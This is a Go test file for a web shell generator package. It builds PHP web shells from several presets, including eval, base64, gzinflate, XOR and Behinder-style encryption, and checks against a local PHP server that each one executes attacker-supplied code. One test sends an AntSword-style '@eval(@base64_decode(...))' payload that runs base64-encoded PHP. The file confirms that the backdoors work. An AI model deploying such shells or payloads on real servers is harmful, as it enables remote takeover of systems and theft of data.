package webshell

import (
	"context"
	"encoding/base64"
	"fmt"
	"io"
	"net"
	"net/http"
	"net/url"
	"os"
	"os/exec"
	"path/filepath"
	"strings"
	"testing"
	"time"
)

func TestKeyFromPassword(t *testing.T) {
	if got := KeyFromPassword("rebeyond"); got != DefaultKey {
		t.Fatalf("md5(rebeyond)[:16] = %q, want DefaultKey %q", got, DefaultKey)
	}
	if got := KeyFromPassword("key"); got != "3c6e0b8a9c15224a" {
		t.Fatalf("md5(key)[:16] = %q", got)
	}
}

// TestAntSwordDefaultPHPWrapperAgainstGeneratedShell sends the same request
// shape as AntSword's PHP base64 encoder (core/php/encoder/base64.js): the
// password parameter carries a self-decoding eval wrapper and a random
// parameter carries the base64-encoded PHP code.
func TestAntSwordDefaultPHPWrapperAgainstGeneratedShell(t *testing.T) {
	if _, err := exec.LookPath("php"); err != nil {
		t.Skip("php not available on PATH")
	}
	dir := t.TempDir()
	gen, err := Generate(GenerateRequest{Preset: "antsword-php"})
	if err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(dir, gen.Filename), gen.Content, 0o644); err != nil {
		t.Fatal(err)
	}
	base, stop := startPHPTestServer(t, dir)
	defer stop()
	form := url.Values{}
	form.Set("ant", "@eval(@base64_decode($_POST['rid']));")
	form.Set("rid", base64.StdEncoding.EncodeToString([]byte("echo 'ANTSWORD_PING_OK';")))
	resp, err := http.PostForm(base+"/"+gen.Filename, form)
	if err != nil {
		t.Fatalf("post AntSword-style form: %v", err)
	}
	defer resp.Body.Close()
	body, _ := io.ReadAll(resp.Body)
	if !strings.Contains(string(body), "ANTSWORD_PING_OK") {
		t.Fatalf("AntSword wrapper not executed by generated shell: %q", body)
	}
}

// TestPHPGeneratedShellsAgainstPHP runs each PHP preset in a real `php -S`
// server and drives it through the matching Client protocol. Skipped when php
// is not installed on the build host.
func TestPHPGeneratedShellsAgainstPHP(t *testing.T) {
	if _, err := exec.LookPath("php"); err != nil {
		t.Skip("php not available on PATH")
	}
	cases := []struct {
		preset   string
		password string
		key      string
	}{
		{"php-eval", "pass", ""},
		{"antsword-php", "ant", ""},
		{"php-base64", "pass", ""},
		{"php-gzinflate", "pass", ""},
		{"php-xor", "pass", "e45e329feb5d925b"},
		{"php-behinder", "pass", "e45e329feb5d925b"},
	}
	dir := t.TempDir()
	type tc struct {
		preset Preset
		file   string
		key    string
	}
	var prepared []tc
	for _, c := range cases {
		gen, err := Generate(GenerateRequest{Preset: c.preset, Password: c.password, Key: c.key})
		if err != nil {
			t.Fatalf("Generate(%s): %v", c.preset, err)
		}
		p, ok := FindPreset(c.preset)
		if !ok {
			t.Fatalf("preset %s missing", c.preset)
		}
		if err := os.WriteFile(filepath.Join(dir, gen.Filename), gen.Content, 0o644); err != nil {
			t.Fatalf("write %s: %v", gen.Filename, err)
		}
		prepared = append(prepared, tc{preset: p, file: gen.Filename, key: c.key})
	}

	base, stop := startPHPTestServer(t, dir)
	defer stop()
	client := NewClient(8*time.Second, false)
	for _, item := range prepared {
		item := item
		t.Run(item.preset.Key, func(t *testing.T) {
			spec := RequestSpec{
				URL:      base + "/" + item.file,
				Method:   "POST",
				Protocol: item.preset.Protocol,
				Param:    item.preset.Param,
				Key:      item.key,
			}
			out, err := client.Ping(context.Background(), spec)
			if err != nil || !strings.Contains(out, "webshell_ping_ok") {
				t.Fatalf("preset %s protocol %s failed against real PHP: out=%q err=%v", item.preset.Key, item.preset.Protocol, out, err)
			}
		})
	}
}

func startPHPTestServer(t *testing.T, dir string) (string, func()) {
	t.Helper()
	l, err := net.Listen("tcp", "127.0.0.1:0")
	if err != nil {
		t.Fatalf("free port: %v", err)
	}
	addr := l.Addr().String()
	_ = l.Close()
	cmd := exec.Command("php", "-S", addr, "-t", dir)
	cmd.Dir = dir
	var out strings.Builder
	cmd.Stdout = &out
	cmd.Stderr = &out
	if err := cmd.Start(); err != nil {
		t.Fatalf("start php -S: %v", err)
	}
	base := "http://" + addr
	deadline := time.Now().Add(5 * time.Second)
	for time.Now().Before(deadline) {
		conn, derr := net.DialTimeout("tcp", addr, 150*time.Millisecond)
		if derr == nil {
			_ = conn.Close()
			break
		}
		time.Sleep(50 * time.Millisecond)
	}
	stop := func() {
		if cmd.Process != nil {
			_ = cmd.Process.Kill()
		}
		_, _ = cmd.Process.Wait()
		if t.Failed() {
			fmt.Printf("php -S log:\n%s\n", out.String())
		}
	}
	return base, stop
}
